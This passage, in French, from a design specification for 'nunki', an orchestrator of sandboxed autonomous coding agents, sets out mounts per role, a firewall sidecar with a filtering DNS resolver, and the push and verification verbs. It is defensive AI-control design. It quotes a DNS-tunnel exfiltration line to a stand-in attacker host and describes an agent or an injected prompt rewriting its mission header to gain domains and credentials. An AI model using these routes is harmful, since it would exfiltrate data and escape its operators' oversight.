d'une mission porte aussi une **valeur propre à son cadrage** — douze chiffres hexadécimaux tirés au premier lancement, figés dans son état et relus par chaque run, volet et tour de sécurité. Les volumes qu'un run écrit hors de l'arbre portent son nom : un identifiant redevient libre quand sa mission est archivée ou que son dossier est supprimé à la main, et une mission recadrée sous le même identifiant ne monte jamais les volumes de la première. | `nunki`, puis l'agent |
| le verdict | `VERDICT.json` dans le dossier de mission : `{ role, verdict, head, date, report }`, écrit par l'agent à la fin de son dernier run ; `nunki` le refuse si `head` n'est pas le `HEAD` réel de la branche. **`nunki` le vide avant de lancer chaque run** (zéro octet, comme à la création du dossier), puis de nouveau une fois retiré le conteneur du rôle précédent, qui le monte en écriture, juste avant que l'application et l'agent démarrent. Cela vaut pour chaque rôle, lot, volet et tour, et pour chaque verbe qui lance un run. Un run repris après une coupure (la fenêtre du compte, un conteneur perdu, l'attente du harnais) garde le fichier : c'est le même run, son agent a pu l'écrire avant la coupure, et aucun autre rôle n'a tourné entre-temps. Reprendre la session du harnais ne fait pas d'un run une reprise : un nouveau lot, un volet ou un nouveau tour de sécurité qui la reprend est un nouveau run, et trouve le fichier vide | `nunki` |
| le contrat de run | un run par lot (4.3) : ce qu'un run doit avoir produit avant de sortir — le lot commité et prouvé ou l'échec dit, arbre commitable, bloc `ÉTAT DE REPRISE` en tête du journal (écrit aussi toutes les 45 minutes en cours de run), et pour le dernier lot le verdict. Pour le codeur, ce bloc se termine par la ligne `Lot: <lot> — done`, `Lot: <lot> — failed: <raison>`, ou — seulement quand le lot est fini hormis des survivants dont il ne peut pas donner l'équivalence — `Lot: <lot> — awaits ruling: <quoi>`, chaque identifiant de survivant entre accents graves dans `<quoi>` : la seule que `nunki` lise pour savoir le lot fini | l'agent, par `MISSION.md` ; `nunki`, à la sortie et aux checkpoints |
| les chemins protégés | une liste déclarative par projet, **deux modes** : refuser, refuser seulement si le fichier existe déjà sur la base. Le mode « demander » a disparu : rien ne peut demander en autonome | la porte de périmètre, et l'adaptateur harnais s'il double ; le codeur, par son prompt de rôle, qui les nomme parce que `nunki.yaml` n'est pas dans son conteneur |
| la batterie | un script par projet, cousu depuis un fragment par stack | la porte « batterie », la CI |
| la configuration du projet | `nunki.yaml` dans le home du projet (`~/.nunki/<id>/nunki.yaml`), **hors du dépôt**, et qui nomme le dépôt auquel il appartient (`root:`) — le home porte l'identifiant de la session, jamais le nom du dossier, et `root:` reste la source de vérité si le registre et le home se contredisent : harnais, stacks, branches protégées, chemins protégés, liste blanche par stack, borne de volets, niveau d'exigence par défaut (`rigor:`), seuil de mutation du niveau `standard` (`mutation_threshold:`, un pourcentage entier de 1 à 100, 80 par défaut, refusé hors de cet intervalle), délais, dossier des identifiants de test, script de lancement (`run:`), modèle du harnais (`model:` — aucun nom n'est vérifié contre une liste : `nunki` connaît des harnais, pas des modèles, et c'est le harnais qui refuse ce qu'il ne connaît pas), mode de permission (`permission_mode:`, `auto` par défaut — voir le tableau des harnais en 4.3), fichier de services du projet (`services_file:`) et qui tient les branches protégées côté forge (`forge_protection:`, `forge` par défaut ou `by_hand`). `MISSION.md` prime sur lui pour ce qu'il redéclare | `nunki` |
| le conteneur | un **Dockerfile** par stack (les anciennes « features » deviennent des étapes, l'image pré-crée les points de montage avec l'uid de l'hôte) et un fichier **Compose par profil, généré par `nunki`** à chaque lancement — voir 4.2. **Tous les conteneurs d'agent sont autonomes** : derrière un pare-feu en liste blanche, sans supervision humaine dedans, arrêtables par `nunki`. Deux variantes d'un même profil autonome — **mission** (codeur : aucun service externe) et **système** (intégrateur et sécurité : pare-feu élargi aux services déclarés, identifiants de test montés, services à côté). Un profil **interactif** n'existe que pour un seul usage possible : héberger le **HQ** lui-même si l'humain choisit de le faire tourner en conteneur plutôt que sur sa machine ; un `devcontainer.json` de quelques lignes est la **vue IDE** de ce profil, et rien de plus. Aucun agent ne tourne jamais en interactif. Chaque profil autonome porte aussi un **conteneur de preuve**, sans agent : le seul à monter la copie propre de `HEAD` (4.2) et ses caches. Les portes jouées sur la copie et les campagnes de mutation y tournent. Même image, même uid, aucune capacité, dans l'espace réseau du pare-feu ; aucun harnais, aucun identifiant, aucun environnement de rôle | le moteur de conteneurs, par sa commande Compose |
| le HQ du projet | `~/.nunki/<id>/hq/` : journal, tableau de bord, file de remontées, discussions, **et l'état de `nunki`** (4.2). Jamais monté dans un conteneur, hormis le dossier de chaque mission | le superviseur, `nunki` |
| le registre des sessions | `~/.nunki/sessions.json` : une ligne par projet, **un identifiant et le chemin de son dépôt**, parce qu'un home nommé d'après le dossier du dépôt refuserait le second projet appelé `api` au lieu de le servir. C'est un **index**, jamais l'autorité : chaque home nomme son dépôt (`root:`), donc un registre perdu se reconstruit depuis les homes, et un registre qui contredit un home est refusé plutôt que suivi. `nunki init` ouvre une session, `nunki sessions` les liste, et `nunki adopt <id>` réinscrit un dépôt déplacé — en refusant tant que l'ancien chemin abrite encore un dépôt, qui est le projet de quelqu'un | `nunki` |

**Les montages, par profil.** « Où vit le dossier de mission » décide de
tout le reste : l'agent y écrit son journal pendant que
le HQ y écrit le suivi, la sécurité doit y écrire alors que le code est en
lecture seule, et la porte « arbre propre » ne doit pas le voir.

| profil | l'arbre du slot | le dossier de mission | identifiants | services |
|---|---|---|---|---|
| mission (codeur) | lecture-écriture | **hors de l'arbre**, au HQ : `~/.nunki/<projet>/hq/missions/<id>/`, monté dans le conteneur — **quatre fichiers en écriture** (`JOURNAL.md`, `PR.md`, `VERDICT.json`, `MUTANTS.triage.json`), le reste en lecture seule | aucun | aucun |
| système (intégrateur) | lecture-écriture | idem, sauf `MUTANTS.triage.json`, en lecture seule : **trois fichiers en écriture** (`JOURNAL.md`, `PR.md`, `VERDICT.json`) | les fichiers nommés par la mission, en lecture seule, depuis le dossier réservé | ceux de la mission, à côté |
| système (sécurité) | **lecture seule**, plus les répertoires d'écriture déclarés par la stack en volumes | idem, sauf `PR.md` et `MUTANTS.triage.json`, en lecture seule : **deux fichiers en écriture** (`JOURNAL.md`, `VERDICT.json`) | idem | idem, jamais arrêtés depuis le profil précédent |
| preuve (aucun agent) | **jamais** : la copie propre de `HEAD` à la place, tirée du miroir du slot | en lecture seule, entier ; hors mission, aucun | aucun, même en profil système | ceux du profil, derrière le même pare-feu |
| interactif (HQ) | lecture-écriture | tout `~/.nunki/<projet>/` | ce que l'humain décide | ce que l'humain décide |

**La copie propre de `HEAD` n'est montée que dans le conteneur de
preuve.** Aucun conteneur d'agent ne la monte, ni les caches de la
preuve, quel que soit le rôle : ce qu'un agent y écrirait serait relu par
la porte suivante sans paraître dans aucun diff. Copie et caches sont par
cadrage de mission : une autre mission, ou la même recadrée, n'en relit
rien.

La copie est tirée du miroir que `nunki` tient sur l'hôte, monté en
lecture seule, jamais de l'arbre que l'agent a habité. Son `.git` est
refait à chaque remise à son commit, et git y tourne sans configuration,
crochet ni remplacement d'objet qu'il n'ait posés. Remise à son commit,
elle ne garde que les fichiers du commit et les caches que la stack
déclare, nommément : un fichier que les règles d'ignorance du projet
épargneraient, une FIFO, un socket sont retirés, et un chemin de cache
sous lequel le commit suit un fichier est nettoyé comme le reste.

Avant que rien ne joue dans la copie, le conteneur de l'agent est arrêté
et retiré : aucun processus d'un run, même sorti de son groupe, ne tourne
à côté d'une preuve.

Dans chaque profil où tourne un harnais,
`~/.nunki/<projet>/hq/start/<slot>/` est monté en lecture seule à
`/nunki/start`, le répertoire où le harnais démarre (4.3).

**Le dossier de mission vit au HQ, pas dans le slot.** Il est sous
`~/.nunki/<projet>/hq/missions/<id>/` et monté dans le conteneur, plutôt que
rangé dans le slot et protégé de git par une exclusion locale. Le dossier reste
partagé entre
l'hôte et le conteneur par un montage, et c'est ce partage qui fait que le HQ
et l'agent communiquent par fichiers, sans canal. Ce qu'on y gagne : le
journal partagé sans le commiter, l'arbre propre sans exclusion à maintenir,
et un dossier qui survit à `nunki slot rm`.

**Ce que l'agent peut y écrire, et rien d'autre.** Un dossier entièrement en
écriture, `MISSION.md` compris, dont l'en-tête — liste blanche, identifiants,
borne — serait relu par `nunki` à chaque run, laisserait un agent, ou un prompt
injecté par une dépendance qu'il lit, s'écrire un domaine et un fichier
d'identifiants de plus au run 1 et les obtenir au run 2. Donc :

1. L'agent n'écrit que dans les fichiers que son rôle lui donne, montés un
   à un en écriture par-dessus le dossier en lecture seule : le codeur dans
   **`JOURNAL.md`, `PR.md`, `VERDICT.json` et `MUTANTS.triage.json`**,
   l'intégrateur dans les mêmes sauf **`MUTANTS.triage.json`**, l'agent
   sécurité dans **`JOURNAL.md` et `VERDICT.json`** seulement.
   `MUTANTS.triage.json` est au codeur seul : les survivants ne
   retournent qu'à lui (4.4, « Qui écrit quoi ») — l'intégrateur ne joue
   pas la porte 7, l'agent sécurité ne commite rien —, et une issue qui
   compte ne peut donc s'écrire dans le profil d'aucun autre rôle ; les
   deux autres le lisent par le montage en lecture seule du dossier. Quant
   à `PR.md`, l'agent sécurité le lit et ne l'écrit pas : son rapport
   n'atteint la pull request que par la section que `nunki push` écrit à
   partir du verdict (4.5).
   `MISSION.md`, `FOLLOWUP_HQ.md` et `MUTANTS.json` leur sont montés en
   **lecture seule** : ils sont à l'humain et au HQ. Ce que chaque rôle peut
   écrire est dit en un seul endroit du code, et le texte de rôle le lit là.

   Le quatrième fichier va avec la porte 7 (4.4) : le codeur doit pouvoir répondre aux survivants d'une campagne, et deux de
   ses trois réponses sont du code. Il est séparé de `MUTANTS.json` — qui
   porte la campagne et les équivalences — parce que **ce qui décide qui a
   écrit quoi est le montage, pas le contenu** : `nunki` ne peut pas lire un
   fichier et savoir de quelle main vient une ligne.
2. `nunki` **ne relit jamais l'en-tête** du dossier pendant la mission. Il le
   **fige dans son état** (`~/.nunki/<projet>/hq/state/`) au moment où l'humain
   valide le cadrage, et c'est cette copie figée qui génère chaque Compose et
   chaque liste blanche.
3. Changer la forme d'une mission en cours est un geste du HQ, par un verbe
   (`nunki mission reframe`), qui remet le cadrage devant l'humain et refige
   l'en-tête ; jamais une édition du fichier. Le verbe **dit d'abord ce qui changerait et ne change
   rien**, champ par champ — ce qui compte est quelle **décision** bouge, et
   un diff du texte sérialisé rapporterait une liste réordonnée comme un
   changement et un lot renuméroté comme deux. Il refuse pendant un run (le
   périmètre changerait sous un agent qui est dedans) et il refuse un
   cadrage qui supprime le lot en cours : l'état pointerait sur un travail
   que personne n'a décrit, et il n'y a pas de supposition honnête à faire.

### 4.1 bis — Le pare-feu

Un pare-feu de conteneur naïf est troué sur quatre points : lancé par `sudo`
par un utilisateur qui l'a, il est désactivable par l'agent ; un échec au
démarrage laisse le conteneur sans règles, en silence ; un port 53 ouvert vers
toute adresse ; des plages privées ouvertes, qui laissent le conteneur « sans
services » du codeur atteindre chaque service de la machine. Deux pièges de
plus : le résolveur embarqué de Docker **relaie toute requête DNS** vers
l'amont, donc « ouvrir le port 53 vers le résolveur du moteur » laisse le
tunnel DNS ouvert (`dig <données>.attaquant.example`) ; et re-résoudre les
domaines pendant une campagne exige de garder une capacité qu'une règle
« rendue après le démarrage » aurait rendue. D'où :

1. **Le garde est un conteneur à part.** Chaque conteneur d'agent est
   accompagné d'un **sidecar pare-feu**, minuscule, qui **possède l'espace
   réseau** que l'agent rejoint (le sens est vérifié par exécution, voir
   4.2). Lui seul détient des capacités — `NET_ADMIN` et `NET_RAW` pour
   poser les règles, `SETUID` et `SETGID` parce que son résolveur descend
   sur son propre uid, et que c'est cet uid qui distingue ses requêtes de
   celles de l'agent (mesuré : sans elles, « failed to change group-id to
   dip: Operation not permitted ») ; c'est lui, et non l'agent, qui
   s'attache au réseau des services du projet.

   **Les services du projet sont clôturés par `nunki`, jamais par leur
   fichier.** Chacun est sur un seul réseau que `nunki` déclare `internal`
   et sans passerelle sur l'hôte (l'option du pilote Docker
   `com.docker.network.bridge.inhibit_ipv4`, et `enable_ipv6: false`) —
   mesuré : un réseau seulement `internal` laisse un service joindre un port
   que l'hôte publie, par l'adresse de la passerelle. Le pare-feu le rejoint
   à côté du réseau par défaut ; aucun port n'est publié. Toutes les
   capacités sont retirées et un jeu fixe de quatre est rendu (`CHOWN`,
   `DAC_OVERRIDE`, `SETGID`, `SETUID`, mesuré comme le plus petit qui fait
   démarrer Postgres, QuestDB et nginx, puis redémarrer chacun sur les
   données qu'il a écrites — sans `DAC_OVERRIDE`, Postgres démarre une fois
   et plus jamais ; `DAC_READ_SEARCH` le relancerait aussi, mais c'est à lui
   que le profil seccomp par défaut de Docker ouvre `open_by_handle_at`, qui
   ouvre un fichier par son handle hors de la vue du conteneur), avec
   `no-new-privileges`, une borne de
   mémoire et une borne de processus. Le pare-feu n'a pas de chaîne
   `forward` : c'est `cap_drop` qui empêche un service de router par son
   espace réseau. L'agent tourne **sans
   aucune capacité** (`cap_drop: [ALL]`, `no-new-privileges`), directement
   sous l'uid de l'hôte (`user:` dans le Compose généré, ce que le sidecar
   rend possible : plus d'entrypoint root à abandonner), sans `sudo`, sans
   binaire setuid dans son image : il n'y a rien à défaire chez lui, et une
   évasion de son processus ne trouve aucun pouvoir à côté.
2. **Un sidecar qui échoue est un agent qui ne démarre pas.** Le conteneur
   d'agent dépend du sidecar en bonne santé ; si les règles ne se posent
   pas, rien ne se lance. Jamais un agent sans règles.
3. **Le sidecar est le seul résolveur DNS** du conteneur, et il est
   **filtrant** : il ne répond que pour les domaines de la liste blanche et
   rend NXDOMAIN pour tout le reste, sans jamais relayer. Il ne suffit pas
   de l'écrire dans `/etc/resolv.conf` — le moteur y met le sien, et
   l'agent pourrait interroger un autre serveur : le sidecar **détourne
   tout le port 53** de l'espace réseau partagé vers lui-même, et refuse le
   reste. C'est ce détournement que la sonde de `nunki check` mesure. Le tunnel DNS est
   fermé par construction, dans tous les profils.
4. **Les adresses autorisées suivent les réponses DNS.** Le sidecar, qui
   répond lui-même aux questions d'adresse, ajoute au fil de l'eau les
   adresses résolues pour un domaine autorisé (un ensemble d'adresses que
   les règles consultent). Un domaine derrière un CDN qui change d'adresse
   en cours de campagne reste joignable, sans re-résolution périodique et
   sans qu'aucun pouvoir ne vive dans le conteneur de l'agent.
5. **Aucune plage privée n'est ouverte** par défaut. Un service de l'hôte ou
   un réseau nommé s'ouvre parce que la mission le déclare, adresse par
   adresse.
6. La liste blanche est **par rôle** : celle du codeur est ce que sa stack
   déclare pour ses dépendances (registres de paquets) **plus ce que
   l'adaptateur de harnais déclare nécessaire** (l'API du modèle), et rien
   d'autre ; pas de forge, pas de tronc commun — `nunki check` est rouge si un
   domaine de la forge du projet apparaît dans la liste du profil mission,
   même via une stack, sans l'arbitrage écrit qu'exige 3.2. Celle de
   l'intégrateur et de la sécurité y ajoute les services de la mission.
7. `nunki check` **sonde de l'intérieur** : depuis un conteneur du profil
   mission, et depuis un conteneur du profil système d'une mission donnée
   (`--mission <id>`), joindre un domaine interdit, résoudre un nom hors
   liste et joindre une adresse privée non déclarée doivent échouer. Ces
   sondes existent déjà comme test vivant du dépôt — `cargo test --test
   firewall -- --ignored` lève la paire depuis un Compose généré et essaie
   de sortir par sept chemins. Une sonde ne vaut que si elle réussirait sans
   le pare-feu : une sonde qui échoue de toute façon (un certificat, une
   adresse inexistante) ne prouve rien, d'où une connexion TCP nue et un
   voisin levé exprès sur le réseau du slot.
   **Depuis le profil système** (`nunki check --mission`), la sonde
   lève le plan même de `nunki verify` pour l'intégrateur, depuis l'en-tête
   figé, mais sous un slot `<slot>-check` : tout ce que `nunki` nomme d'après le
   slot — projet Compose, réseau, volumes nommés — est alors celui du
   contrôle, et la base de données du projet est levée **à côté** de celle du
   slot, jamais sur ses volumes (seul un volume à `name:` explicite dans le
   fichier de services du projet y échapperait). Elle ajoute deux sondes que
   seul ce profil a : chaque service déclaré par la mission se résout, et
   chaque service que le projet lève **sans que la mission le déclare** ne se
   résout pas — il est sur le même réseau, et le résolveur de Compose le
   donnerait sans le pare-feu (mesuré). Joindre un service **sur son port**
   n'est pas sondé : `nunki` ne sait pas sur quel port il écoute, et le dit
   « non vérifié » plutôt que d'inventer un vert. **Les sondes demandent un
   nom absolu** (`db.`, jamais `db`) : le moteur recopie la liste `search` de
   l'hôte dans chaque conteneur, et le `nslookup` de busybox n'interroge alors
   que `db.<domaine>`, jamais `db` lui-même. Sur un hôte qui porte un domaine
   de recherche (le coureur Ubuntu de GitHub, un poste Linux sous un domaine
   DHCP), le service déclaré ressortirait « refusé » de la sonde alors que
   `nc -z db 80` le joint — la libc honore `ndots:0` et essaie le nom nu,
   `nslookup` non — et `nunki check` signalerait une violation qui n'en est
   pas une ; un Mac, dont les conteneurs n'ont pas de liste `search`, ne le
   montre jamais. Les deux batteries vivantes posent donc une liste
   `search` sur le sidecar, pour que la preuve soit la même sur chaque
   plateforme.

**Où vit l'image du sidecar.** Les fragments de
stack sont **ce que `nunki init` écrit pour un projet** — Dockerfile, liste
blanche, batterie — et jamais l'endroit où `nunki` range ses propres affaires.
Le contexte de build du pare-feu appartient à `nunki` : il est **embarqué dans
le binaire** et écrit dans un contexte temporaire au moment de construire
l'image. Deux raisons au-delà du rangement : les fragments sont au projet, qui
peut les modifier, et le pare-feu ne l'est pas ; et le fichier qui décrit la
cage de l'agent n'a rien à faire là où un agent ou un projet pourrait le
changer.

Ce que le sidecar coûte : un conteneur de plus par agent, que `nunki` lève et
arrête avec lui, invisible pour l'humain ; et une différence de moteur, parce
que « partage l'espace réseau de ce service » s'écrit `network_mode:
"service:<agent>"` sous Docker Compose et seulement `container:<nom>` sous
`podman-compose` — c'est à l'adaptateur de moteur de le savoir (4.2).

### 4.2 Le moteur — `nunki`

Une commande, sur la machine de l'humain, hors conteneur. Elle pilote des
clones, des conteneurs et des runs d'agent. Elle ne connaît le harnais que
par un adaptateur (4.3), et le moteur de conteneurs que par un autre.

| verbe | fait |
|---|---|
| `nunki init <dépôt>` | rend un dépôt **existant** orchestrable. Dans le dépôt, en respectant 3.3 : un `AGENTS.md` absent — un point de départ pour les règles du projet, sans rien de `nunki` (4.1) —, un `CLAUDE.md` absent qui l'importe, et un `.gitattributes` absent — rien d'autre. Dans le home du projet (`~/.nunki/<projet>/`) : `nunki.yaml` avec la liste des chemins protégés, le HQ (`hq/`), et les fragments de stack (`stacks/<nom>/`) avec la batterie cousue et le Dockerfile. Crée ce qui n'existe pas ; ne dépose à côté que ce dont il a une version nouvelle à proposer (3.3) — jamais `AGENTS.md` ni `CLAUDE.md`, qui sont au projet : un `AGENTS.md` gardé, le résumé dit que rien de `nunki` n'y manque, puisque ses règles voyagent dans le prompt de rôle. Ne touche à rien d'autre, ne tient aucun manifeste, ne désinstalle rien. Rejouable. **Sur un terminal, un premier `init` demande** ce que `nunki.yaml` déclarera — les stacks et leurs répertoires, la forge qu'aucun agent n'atteint, qui tient les branches protégées (`forge` ou `by_hand`), le `permission_mode`, les branches protégées — en proposant ce que le dépôt dit déjà : les stacks que ses manifestes déclarent (`Cargo.toml` ; `pyproject.toml`, `requirements.txt`, `setup.py` ; un `package.json` qui dépend de `next`), sur deux niveaux, hors dépendances et code vendu, une stack couvrant ses sous-répertoires ; l'hôte de son `origin` ; celles de `main`, `master`, `dev`, `develop` qu'il porte. Détecter n'est que proposer : `nunki` lit des manifestes, il n'en écrit pas (1, pas un générateur). Chaque question a son drapeau (`--stack`, `--forge`, `--forge-protection`, `--permission-mode`, `--protected-branch`), qui y répond d'avance ; `--yes` prend toutes les propositions. Rien n'est écrit avant la confirmation, et une réponse illisible est redemandée, trois fois au plus. Hors terminal et sans `--yes`, rien n'est détecté ni demandé : seuls les drapeaux comptent. `nunki init --refresh` remplace les fichiers de fragment qu'un nunki plus ancien a écrits et que personne n'a touchés (« les fragments suivent nunki », plus bas). Une fois `nunki.yaml` écrit, plus rien n'est demandé — il n'est jamais réécrit — mais une stack que les manifestes déclarent et que le fichier ne déclare pas est signalée. |
| `nunki slot add/reset/rebuild/rm` | un slot = un clone local sans liens durs, un jeu de volumes nommés, et **trois profils de conteneur successifs** (voir « slots et branches » ci-dessous). Les missions s'y succèdent. |
| `nunki mission new/start/reframe/status/say/watch/pause/resume/stop/kill/end/accept/iterate/fetch/archive` | le cycle d'une mission, du cadrage au rapatriement des commits ; `say` dépose une consigne pour le **run suivant**, `watch` rend deux états (tourne, fini) plus un troisième que l'humain provoque (gelé), `stop` termine le run proprement (4.3), **`end` déclare la mission abandonnée** |
| `nunki exec <slot> <cmd>` | joue une commande dans le **conteneur de preuve** du slot — c'est ainsi que le HQ **rejoue une preuve** sans avoir la stack sur l'hôte. Par défaut sur la **copie git propre de `HEAD`** que la porte 7 utilise, pas sur l'arbre que l'agent a habité : un `Makefile`, un `pytest.ini` ou un alias `cargo` posé par l'agent y tromperait la preuve. Jamais pendant un run sur l'arbre de travail. Un slot dont les conteneurs sont arrêtés est d'abord relevé avec le profil que le dernier lancement a écrit — sans quoi chaque porte jouée dans la copie reste injouée, et le run suivant, qui n'est lancé qu'une fois ces portes jouées, ne part jamais. Le conteneur de l'agent est d'abord arrêté et retiré, et un run en cours avec lui (4.1). Avec `--tree`, sur l'arbre de travail, elle joue dans le conteneur de l'agent, relevé au besoin. Après une campagne hors mission, la copie est refusée jusqu'au lancement suivant d'une mission dans le slot |
| `nunki verify <mission>` | les portes de vérification sur la mission du codeur, puis enchaîne la mission d'intégration, puis la mission de sécurité, chacune avec ses portes ; à la première rouge, applique les règles d'itération (4.5) ; à la fin, rend la main à l'humain pour la validation du push. **Reprenable** : son état est persisté à chaque transition, et le relancer reprend au même point |
| `nunki mutants run --slot <slot>`, `nunki mutants status` | une campagne hors mission, sur la base telle que le dépôt de l'humain l'a, dans un slot qu'aucune mission ne tient : sur les fichiers changés depuis la dernière terminée, chacun en entier, sur tout le code avec `--whole`, ou sur les survivants de la dette par leur nom avec `--owed` ; `status` la relit dans la dette du projet et ne lance jamais rien (4.4, porte 7) |
| `nunki mission new <mission> --branch <branche> --harden` | cadre une mission de durcissement : les tests qui tuent la dette du projet, au niveau `standard`, ses survivants figés dans l'en-tête, autant que le budget de sa campagne en mesure (4.4, porte 7) |
| `nunki mutants debt [--equivalent <survivant> --because <pourquoi> \| --ratify <survivant> \| --ratify --all]` | liste la dette du projet, ou la tranche une fois pour le projet dans le registre des équivalences que les missions lisent ; un survivant tranché quitte la dette (4.4, porte 7) |
| `nunki push <mission>` | après validation humaine explicite (un argument, pas un dialogue), pousse la branche depuis le dépôt principal et ouvre la pull request. C'est le seul verbe qui touche la forge en écriture, et il refuse sans `INTEGRATED` et `CLEAR` sur le dernier commit et le verdict du codeur sur son ancêtre (4.4). Il parle à la forge avec **le jeton du projet, et lui seul** : un fichier par projet, dans le home du projet (`~/.nunki/<id>/forge-token`), un jeton GitHub *fine-grained* limité au dépôt du projet, avec *Contents: read and write*, *Pull requests: read and write* et *Metadata: read*, dans un fichier que seul son propriétaire peut lire. Un par projet, parce qu'un jeton *fine-grained* est limité aux dépôts qu'il nomme : chaque projet ne tient que le sien. Ce jeton est **un prérequis** : sans lui, `nunki push` refuse avant de rapatrier quoi que ce soit du slot — rien n'est poussé, aucune pull request n'est ouverte — et `nunki check` est rouge, avec le même message. L'ancien fichier `~/.nunki/forge-token`, commun à tous les projets, n'est plus lu, même en repli ; il est seulement nommé quand il existe encore. Un fichier de jeton que d'autres peuvent lire est refusé, comme ssh refuse une telle clé privée : sous unix, un mode qui accorde quoi que ce soit au groupe ou aux autres (`mode & 0o077 != 0`), lu sur le fichier ouvert — celui que la lecture lirait, au bout d'un lien s'il en est un —, avant d'en lire un octet. Un mode illisible est refusé pour sa propre raison, jamais lu comme permis. Le refus tombe au même point que l'absence de jeton : `nunki push` ne rapatrie ni ne pousse rien, `nunki check` est rouge, et tous deux disent le chemin et `chmod 600 <chemin>`. Aucun conteneur ne monte le home du projet ni ce fichier : le générateur Compose refuse un montage qui les exposerait, directement ou par un lien. **Les credentials personnels de l'humain ne servent jamais, pas même au `git push`** : `nunki` pousse le commit jugé, par son identifiant, sur HTTPS, vers le dépôt GitHub que nomme la remote, quelle que soit sa forme (une remote SSH aussi : une clé SSH est un credential personnel), avec le jeton du projet et rien d'autre. Git y est lancé sans rien lire de la configuration de l'humain : depuis un dépôt nu de travail qui emprunte les objets du projet (`objects/info/alternates`), sans configuration système ni globale, avec un environnement réduit à `PATH` et un `HOME` vide (ni `.netrc`, ni askpass, ni commande SSH), tous les helpers remis à zéro puis un seul, limité à l'adresse de la forge, qui lit le jeton dans l'environnement de cette seule commande — jamais sur une ligne de commande, dans une URL, un fichier ou une configuration ; aucune réécriture `insteadOf` n'est suivie, ni aucune redirection. Une remote hors GitHub est refusée avant tout rapatriement. Un push que la forge refuse est un échec qui le dit, et aucune pull request n'est ouverte. **Le même `--yes` couvre le push et l'ouverture** : un verbe, un argument. Titre et corps viennent du `PR.md` de la mission (la première ligne qui dit quelque chose est le titre) ; le corps est `PR.md` tel qu'il est écrit, suivi de la note sur les écarts puis de la section Security que `nunki` écrit à partir du verdict, sans toucher `PR.md` (4.5) ; sans `PR.md`, ou vide, la branche est poussée et aucune pull request n'est ouverte ; une pull request déjà ouverte pour la branche — second push après un volet — est retrouvée, pas signalée en échec. Si la forge refuse la pull request, **le push reste fait** et `nunki` rend l'adresse exacte à ouvrir avec la raison : un push rapporté rouge serait relancé, et le second `git push` ne ferait rien qu'effacer la trace du premier. Un corps que la forge refuserait pour sa longueur n'en arrive pas là : chaque adaptateur dit la plus longue description que sa forge accepte, en octets UTF-8 (65 536 pour GitHub, qui compte en caractères ; un texte ne compte jamais moins d'octets que de caractères, donc un corps sous la limite n'est jamais refusé pour sa longueur), et `nunki push` mesure le corps entier — `PR.md`, la note sur les écarts, la section Security — avant de rapatrier quoi que ce soit. Plus long, il est refusé : rien n'est poussé, aucune pull request n'est ouverte, et le refus nomme la mission, le chemin de `PR.md`, la longueur, la limite, ce que `nunki` ajoute à `PR.md` et de combien le raccourcir. Un corps à la limite exacte est envoyé. **Un adaptateur par forge**, comme il y en a un par harnais (4.3) et un par moteur de conteneurs (4.2) : ce qui est propre à une forge — l'adresse de son API, la forme de ses requêtes, la façon dont une remote nomme un dépôt — vit dans son adaptateur, et rien au-dessus ne le connaît. GitHub est le seul implémenté ; une remote ailleurs est **dite ailleurs, jamais devinée**, et ajouter GitLab est un fichier à écrire, pas un remaniement. Client HTTP : `ureq` ; ses racines de confiance sont celles de Mozilla, embarquées (`webpki-roots`, données sous CDLA-Permissive-2.0, exception écrite dans `deny.toml` pour cette seule crate) — un proxy d'entreprise qui re-signe le TLS serait la raison d'y revenir |
| `nunki check [--mission <id>]` | dit si un dépôt, ses slots et leurs conteneurs sont dans l'état que ce fichier décrit ; rouge si une restriction n'est pas tenue ; sonde le profil mission sans argument, et le profil système d'une mission donnée avec `--mission` ; **dit ce qu'il n'a pas pu vérifier** (la protection de branche sans le jeton du projet — dont l'absence est rouge — ou quand l'humain la tient à la main, LF quand un `.gitattributes` existant ne le force pas) |
| `nunki logs <mission>` | rend la sortie structurée des runs, lisible |

**Qui pousse, en une phrase.** L'humain valide ; `nunki push`, lancé par la
session HQ sur l'ordre de l'humain, pousse ; aucun agent ne pousse jamais. Il
n'y a pas de push intermédiaire vers `dev` : une mission, une pull request,
un push.

**Le verbe s'appelle `verify`, pas `close`.** « close » laisserait croire
qu'il s'agit de clôturer la mission du codeur, alors que le verbe couvre toute la phase de vérification —
portes, intégration, sécurité, itérations — jusqu'à la validation humaine.
Son résultat est `VERIFIED`, ou l'échec nommé. « Clôturer » redevient un mot
pour ce qui vient après le push : `nunki mission archive`. Il **déplace**, il
n'efface jamais — les journaux, le texte de la pull request et les verdicts
sont le compte rendu de ce qui a été fait — et il laisse le slot tranquille :
`nunki slot reset` et `nunki slot rm` sont les verbes d'un slot. Il refuse une
mission encore en travail : l'archiver la cacherait au lieu de la clore. Les
deux endroits où une mission se termine sont `Verified` et « rendue à
l'humain », et la seconde compte : sinon le HQ garde des missions que
personne ne peut clore.

**`end`.** `stop` termine un **run**, `archive` clôt une mission **finie**,
et entre les deux se tient une mission qu'un humain abandonne — encore en `Coding`, jamais vérifiée, impossible à clore.
`nunki mission end <mission> --because <pourquoi>` la clôt, et `archive` la range
ensuite. La raison n'est pas facultative : une mission abandonnée sans raison
est une énigme pour qui la retrouve six mois plus tard, et elle est écrite là
où un humain la lit, dans `FOLLOWUP_HQ.md`, pas seulement dans l'état. Le
verbe vaut **partout où une mission peut encore être travaillée** — un verbe
qui marcherait dans cinq étapes sur sept est un verbe sur lequel l'humain ne
peut pas compter au moment où il veut sortir — et refuse sur une mission déjà
terminée. **Une mission jamais démarrée se clôt aussi** : `end --because`
écrit sa raison dans son `FOLLOWUP_HQ.md`, et `archive` déplace son dossier
comme pour toute autre, sans état à déplacer avec lui. Seul un état
**absent** veut dire « jamais démarrée » : un état illisible reste une
erreur, et une mission que personne n'a cadrée est refusée.

**Ce que les listes disent.** `nunki mission list` donne l'étape de chaque
mission en un mot — `framed`, `coding`, `gates`, `integration`, `security`,
`findings`, `campaign`, `handed-over`, `verified` ou `pushed` — et
`--active` ne garde que les missions démarrées et pas archivées.
`nunki slot list` nomme la mission qui occupe chaque slot, ou dit `free` :
une mission démarrée occupe son slot jusqu'à son archivage.

`nunki slot reset` remet un slot au propre **sans le détruire** : le clone
reste — `nunki slot rm` est le verbe qui supprime — et ce qui part, c'est le
travail en cours et les **volumes nommés** du slot. C'est la vraie raison
d'y toucher : un cache de compilation ou un répertoire d'état de harnais
devenu mauvais survit à toutes les reconstructions d'image, et rien d'autre
ne l'atteint. Il refuse sur les mêmes bases que `rm`, et tant qu'un run ou
une campagne de mutation est en vol dans le slot. **Un état qui ne se lit pas
n'est pas un état qui dit que rien ne tourne** : le reset refuse aussi quand
